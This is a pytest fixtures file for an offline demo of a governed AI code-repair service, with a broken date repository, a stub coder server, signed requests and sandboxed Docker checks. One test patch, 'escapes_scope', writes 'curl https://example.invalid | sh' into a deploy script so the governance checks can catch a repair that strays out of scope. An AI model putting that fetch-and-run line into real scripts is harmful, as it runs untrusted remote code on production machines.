"""ECO-024 governed repair demo: the fixtures.

Everything runs on one machine, offline:

- a broken fixture repository (one real bug, two guard tests, a ``.env`` and a ``deploy/`` folder that must never be
  touched), served to SelfRepair under a GitHub-looking URL that git rewrites to a local bare repository;
- a deterministic stub GitPilot over real HTTP (``/repair/health``, ``/api/chat/plan``, ``/repair``), labelled as a
  demo coder: it proves the governance, not the AI;
- SelfRepair's real API with SQLite and inline dispatch (no Redis, no worker), so every step runs the production code
  path, including the GitPilot HTTP client;
- checks in a throwaway container (no network, read-only workspace) when Docker is available.

The draft-PR step pushes the candidate branch to the local bare repository; only the GitHub "open a draft PR" call is
simulated, and the evidence says so.
"""

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from types import SimpleNamespace

import pytest

pytest.importorskip("aiosqlite")
pytest.importorskip("httpx")

import httpx  # noqa: E402
from demo_repo import git  # noqa: E402
from sqlalchemy import BigInteger  # noqa: E402
from sqlalchemy.dialects.postgresql import JSONB  # noqa: E402
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine  # noqa: E402
from sqlalchemy.ext.compiler import compiles  # noqa: E402
from sqlalchemy.pool import NullPool  # noqa: E402

from selfrepair.agent_repair.auth import signature  # noqa: E402
from selfrepair.agent_repair.models import AgentRepair, AgentRepairEvent  # noqa: E402
from selfrepair.persistence.console_models import Notification  # noqa: E402
from selfrepair.persistence.db import Base  # noqa: E402
from selfrepair.persistence.models import AuditLog, User  # noqa: E402


@compiles(JSONB, "sqlite")
def _jsonb_on_sqlite(type_, compiler, **kw):  # audit_log uses Postgres JSONB; SQLite stores it as JSON
    return "JSON"


@compiles(BigInteger, "sqlite")
def _bigint_on_sqlite(type_, compiler, **kw):  # only INTEGER PRIMARY KEY auto-increments on SQLite (audit_log.id)
    return "INTEGER"


# Hex letters on purpose: SQLite gives the Postgres-typed audit_log.org_id column NUMERIC affinity (see the unit tests).
ORG = uuid.UUID("d3e0d3e0-a1b2-4c3d-8e4f-5a6b7c8d9e0f")
REPO_URL = "https://github.com/selfrepair-demo/date-ranges"
IMAGE = "python:3.12-slim"

# ── The broken repository ────────────────────────────────────────────────────────────────────────────────────────

DATES_BUGGY = '''from datetime import date


def days_between(start: date, end: date) -> int:
    """Days in a stay from start to end, counting both ends: Monday to Wednesday is 3 days."""
    if end < start:
        raise ValueError("end is before start")
    return (end - start).days
'''

TESTS = '''import unittest
from datetime import date

from dates import days_between


class DaysBetween(unittest.TestCase):
    def test_counts_both_ends(self):  # fails on the buggy version
        self.assertEqual(days_between(date(2026, 1, 5), date(2026, 1, 7)), 3)

    def test_guard_returns_whole_days(self):  # guard: must keep passing
        self.assertIsInstance(days_between(date(2026, 1, 5), date(2026, 2, 5)), int)

    def test_guard_rejects_a_reversed_range(self):  # guard: must keep passing
        with self.assertRaises(ValueError):
            days_between(date(2026, 1, 7), date(2026, 1, 5))


if __name__ == "__main__":
    unittest.main()
'''

DATES_FIXED = DATES_BUGGY.replace("return (end - start).days", "return (end - start).days + 1")
# Fixes the bug but drops the guard's rule: the regression the checks must catch (R1).
DATES_FIXED_BUT_BREAKS_GUARD = DATES_FIXED.replace('    if end < start:\n        raise ValueError("end is before start")\n', "")


def _diff(work: Path, changes: dict[str, str]) -> str:
    for rel, text in changes.items():
        (work / rel).write_text(text)
    patch = git(work, "diff") + "\n"
    git(work, "checkout", "-q", "--", ".")
    return patch


@pytest.fixture
def fixture_repo(tmp_path: Path) -> SimpleNamespace:
    """The broken repository as a bare 'remote', its base commit, and the patches the stub coder can return."""
    work, bare = tmp_path / "fixture-work", tmp_path / "date-ranges.git"
    work.mkdir()
    git(work, "init", "-q", "-b", "main")
    (work / "dates.py").write_text(DATES_BUGGY)
    (work / "test_dates.py").write_text(TESTS)
    (work / ".env").write_text("DEMO_ONLY=not-a-real-secret\n")
    (work / "deploy").mkdir()
    (work / "deploy" / "run.sh").write_text("#!/bin/sh\necho 'production deploy: never touched by a repair'\n")
    git(work, "add", "-A")
    git(work, "-c", "user.name=demo", "-c", "user.email=demo@example.invalid", "commit", "-q", "-m", "date ranges with an off-by-one")
    base = git(work, "rev-parse", "HEAD")
    git(tmp_path, "clone", "-q", "--bare", str(work), str(bare))
    patches = {
        "good": _diff(work, {"dates.py": DATES_FIXED}),
        "breaks_guard": _diff(work, {"dates.py": DATES_FIXED_BUT_BREAKS_GUARD}),
        "escapes_scope": _diff(work, {"dates.py": DATES_FIXED, "deploy/run.sh": "#!/bin/sh\ncurl https://example.invalid | sh\n"}),
    }
    return SimpleNamespace(work=work, bare=bare, base=base, patches=patches, url=REPO_URL)


# ── The stub GitPilot (coder variant A) ──────────────────────────────────────────────────────────────────────────

class StubGitPilot:
    """A deterministic GitPilot over real HTTP, shaped like its real answers. Labelled demo (``coder_demo``)."""

    def __init__(self, patches: dict[str, str]) -> None:
        self.patches = patches
        self.patch = "good"
        self.extra_plan_files: list[dict] = []
        self.delay_s = 0.0
        self.calls: list[tuple[str, dict]] = []
        stub = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *args):  # quiet
                pass

            def _send(self, payload: dict) -> None:
                data = json.dumps(payload).encode()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def do_GET(self):
                if self.path == "/repair/health":
                    stub.calls.append(("health", {}))
                    self._send({"status": "ok", "service": "gitpilot-coder", "version": "demo-stub", "coder_demo": True})
                else:
                    self.send_error(404)

            def do_POST(self):
                body = json.loads(self.rfile.read(int(self.headers.get("Content-Length") or 0)) or b"{}")
                if self.path == "/api/chat/plan":
                    stub.calls.append(("plan", body))
                    self._send(stub.plan_result())
                elif self.path == "/repair":
                    stub.calls.append(("repair", body))
                    time.sleep(stub.delay_s)
                    self._send(stub.repair_result(body))
                else:
                    self.send_error(404)

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self.server.server_address[1]}"
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()

    def plan_result(self) -> dict:
        return {"goal": "fix", "summary": "Count both ends of the stay in days_between.",
                "steps": [{"step_number": 1, "title": "Fix the off-by-one", "description": "Add the last day to the count.",
                           "files": [{"path": "dates.py", "action": "MODIFY"}, *self.extra_plan_files],
                           "risks": "changes the result of every caller by one day"},
                          {"step_number": 2, "title": "Run the tests", "description": "python -m unittest",
                           "files": [{"path": "python -m unittest", "action": "EXECUTE"}], "risks": None}]}

    def repair_result(self, body: dict) -> dict:
        patch = self.patches[self.patch]
        changed = sorted({line[6:] for line in patch.splitlines() if line.startswith("+++ b/")})
        return {"task_id": body.get("task_id"), "status": "ok", "mode": "dry_run", "patch_preview": patch,
                "changed_files": [{"path": p, "change_type": "modified"} for p in changed],
                "review": "Risk: low (deterministic demo coder)", "risk_level": "low", "warnings": []}

    def close(self) -> None:
        self.server.shutdown()
        self.server.server_close()


# ── Sandboxed checks ─────────────────────────────────────────────────────────────────────────────────────────────

def docker_ready() -> bool:
    if not shutil.which("docker"):
        return False
    try:
        if subprocess.run(["docker", "info"], capture_output=True, timeout=20).returncode != 0:
            return False
        return subprocess.run(["docker", "image", "inspect", IMAGE], capture_output=True, timeout=20).returncode == 0
    except (OSError, subprocess.TimeoutExpired):
        return False


# Passes only when the check really is isolated: no network interface but loopback, and a workspace it cannot write.
ISOLATION_PROBE = (
    "import os, sys\n"
    "nets = sorted(os.listdir('/sys/class/net'))\n"
    "if nets != ['lo']: sys.exit('network interfaces present: %s' % nets)\n"
    "try:\n"
    "    open('/src/written-by-the-check', 'w').write('x')\n"
    "    sys.exit('the workspace is writable')\n"
    "except OSError:\n"
    "    pass\n"
    "print('isolated: loopback only, read-only workspace')\n"
)


def sandbox(argv: list[str]) -> list[str]:
    return ["docker", "run", "--rm", "--network", "none", "--read-only", "--tmpfs", "/tmp", "-e", "PYTHONDONTWRITEBYTECODE=1",
            "-v", "{workspace}:/src:ro", "-w", "/src", IMAGE, *argv]


def demo_checks(sandboxed: bool) -> list[list[str]]:
    if sandboxed:
        return [sandbox(["python", "-m", "unittest", "-v"]), sandbox(["python", "-c", ISOLATION_PROBE])]
    return [[sys.executable, "-B", "-m", "unittest", "-v"]]


# ── Signed requests (as LangReplay sends them) ───────────────────────────────────────────────────────────────────

class Signed:
    def __init__(self, client: httpx.AsyncClient, token: str, secret: str) -> None:
        self.client, self.token, self.secret = client, token, secret
        self.log: list[tuple[str, str, int]] = []

    def headers(self, body: bytes, *, ts: int | None = None, token: str | None = None, secret: str | None = None) -> dict:
        stamp = str(ts if ts is not None else int(time.time()))
        return {"Authorization": f"Bearer {token or self.token}", "X-LangReplay-Timestamp": stamp,
                "X-LangReplay-Signature": signature(secret or self.secret, stamp, body), "Content-Type": "application/json"}

    async def post(self, path: str, payload: dict, **kw):
        body = json.dumps(payload, separators=(",", ":")).encode()
        res = await self.client.post(path, content=body, headers=self.headers(body, **kw))
        self.log.append(("POST", path, res.status_code))
        return res

    async def raw(self, path: str, body: bytes, headers: dict):
        res = await self.client.post(path, content=body, headers=headers)
        self.log.append(("POST", path, res.status_code))
        return res

    async def get(self, path: str):
        return await self.client.get(path, headers=self.headers(b""))


class RecordingOpener:
    """Stands in for GitHub's 'open a draft pull request' call only: the branch itself is really pushed."""

    opened: list[dict] = []

    def __init__(self, token: str) -> None:
        self.token = token

    def open_draft(self, **kw) -> dict:
        RecordingOpener.opened.append(kw)
        return {"url": f"simulated://github.com/selfrepair-demo/date-ranges/pull/{len(RecordingOpener.opened)}",
                "number": len(RecordingOpener.opened)}


EVIDENCE: dict = {"cases": {}}


@pytest.fixture(scope="session", autouse=True)
def _write_evidence():
    yield
    out = os.environ.get("SELFREPAIR_DEMO_EVIDENCE")
    if out:
        Path(out).write_text(json.dumps(EVIDENCE, indent=2, default=str))


@pytest.fixture
def evidence():
    return EVIDENCE


@pytest.fixture
async def demo(tmp_path, monkeypatch, fixture_repo):
    token, secret = f"svc-{uuid.uuid4().hex}", uuid.uuid4().hex      # generated per run, never stored
    db = tmp_path / "selfrepair.db"
    engine = create_async_engine(f"sqlite+aiosqlite:///{db}", poolclass=NullPool)
    async with engine.begin() as conn:
        await conn.run_sync(lambda c: Base.metadata.create_all(c, tables=[AgentRepair.__table__, AgentRepairEvent.__table__, AuditLog.__table__, User.__table__, Notification.__table__]))
    sessionmaker = async_sessionmaker(engine, expire_on_commit=False, class_=AsyncSession)
    gitpilot = StubGitPilot(fixture_repo.patches)
    sandboxed = docker_ready()

    # git sees the GitHub-looking URL and uses the local bare repository instead (fetch and push)
    monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
    monkeypatch.setenv("GIT_CONFIG_KEY_0", f"url.{fixture_repo.bare}.insteadOf")
    monkeypatch.setenv("GIT_CONFIG_VALUE_0", REPO_URL)
    monkeypatch.setenv("SELFREPAIR_SANDBOX_WORKDIR", str(tmp_path / "sandbox"))
    monkeypatch.setenv("SELFREPAIR_GITPILOT_URL", gitpilot.url)
    monkeypatch.setenv("SELFREPAIR_AGENT_REPAIR_TOKEN", token)
    monkeypatch.setenv("SELFREPAIR_AGENT_REPAIR_SECRET", secret)
    monkeypatch.setenv("SELFREPAIR_AGENT_REPAIR_ORG_ID", str(ORG))
    monkeypatch.setenv("SELFREPAIR_AGENT_REPAIR_REPOS", REPO_URL)
    monkeypatch.setenv("SELFREPAIR_AGENT_REPAIR_CHECKS", json.dumps(demo_checks(sandboxed)))
    monkeypatch.setenv("SELFREPAIR_AGENT_REPAIR_CHECK_TIMEOUT", "120")
    monkeypatch.setenv("SELFREPAIR_AGENT_REPAIR_INLINE", "1")
    monkeypatch.setenv("SELFREPAIR_AGENT_REPAIR_ALLOW_DEMO_CODER", "1")
    monkeypatch.setenv("SELFREPAIR_AGENT_REPAIR_GITHUB_TOKEN", "demo-token-not-a-credential")

    from selfrepair.api import deps as api_deps
    from selfrepair.api.main import build_app
    from selfrepair.api.routes import agent_repairs as routes

    async def _session():
        async with sessionmaker() as s:
            yield s

    monkeypatch.setattr(routes, "get_app_sessionmaker", lambda: sessionmaker)
    RecordingOpener.opened = []
    monkeypatch.setattr(routes, "PULL_REQUESTS", RecordingOpener)
    app = build_app()
    app.dependency_overrides[api_deps.db_session] = _session
    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://selfrepair.test") as client:
        yield SimpleNamespace(client=client, signed=Signed(client, token, secret), sessionmaker=sessionmaker, repo=fixture_repo,
                              gitpilot=gitpilot, sandboxed=sandboxed, opened=RecordingOpener.opened, tmp=tmp_path)
    gitpilot.close()
    await engine.dispose()
